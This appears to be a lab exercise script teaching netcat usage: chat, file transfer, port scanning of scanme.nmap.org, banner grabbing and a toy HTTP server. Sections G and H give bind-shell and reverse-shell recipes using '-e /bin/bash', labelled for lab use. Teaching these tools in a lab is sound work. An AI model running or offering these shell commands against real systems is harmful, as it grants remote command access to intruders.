#!/usr/bin/env bash
# Experiment 20: Netcat for connectivity testing, chat, file transfer, port scanning.
# Two terminals required for client/server demos.

set -euo pipefail

# ===========================================================================
# A. Simple TCP chat
# ===========================================================================
# Server (terminal 1):
#     nc -lvnp 4444
# Client (terminal 2):
#     nc <server-ip> 4444
# Type lines on either side; both sides see them.

# ===========================================================================
# B. UDP chat
# ===========================================================================
# Server: nc -u -lvnp 5555
# Client: nc -u <server-ip> 5555
# (no handshake; messages may be lost or out of order)

# ===========================================================================
# C. File transfer
# ===========================================================================
# Receiver: nc -lvnp 4444 > received.bin
# Sender  : nc <ip> 4444 < send.bin
# Cancel sender (Ctrl-C) when done; on BSD nc, add -q 1 to auto-close.

# Tar pipe — preserves permissions:
# Receiver: nc -lvnp 4444 | tar xvf -
# Sender  : tar cf - ./payload | nc <ip> 4444

# ===========================================================================
# D. Port scan with -z (zero I/O) + -v
# ===========================================================================
nc -zv scanme.nmap.org 20-25 80 443
# Output for each open port:
# Connection to scanme.nmap.org 22 port [tcp/ssh] succeeded!

# ===========================================================================
# E. Banner grab
# ===========================================================================
echo -e "HEAD / HTTP/1.0\r\n\r\n" | nc -w 5 scanme.nmap.org 80

# ===========================================================================
# F. Tiny single-shot HTTP server
# ===========================================================================
# while true; do
#   { echo -e "HTTP/1.1 200 OK\r\nContent-Length: 13\r\n\r\nHello, world!"; } | nc -lvnp 8080
# done

# ===========================================================================
# G. Simple bind shell  (LAB ONLY)
# ===========================================================================
# Victim:    nc -lvnp 4444 -e /bin/bash       # OpenBSD nc has no -e; use ncat
# Attacker:  nc <victim-ip> 4444

# ===========================================================================
# H. Reverse shell via ncat (ships with nmap)
# ===========================================================================
# Listener  : ncat -lvnp 4444
# Victim    : ncat <listener-ip> 4444 -e /bin/bash

# ===========================================================================
# I. TLS-wrapped chat with ncat
# ===========================================================================
# Server: ncat --ssl -lvnp 4444
# Client: ncat --ssl <ip> 4444
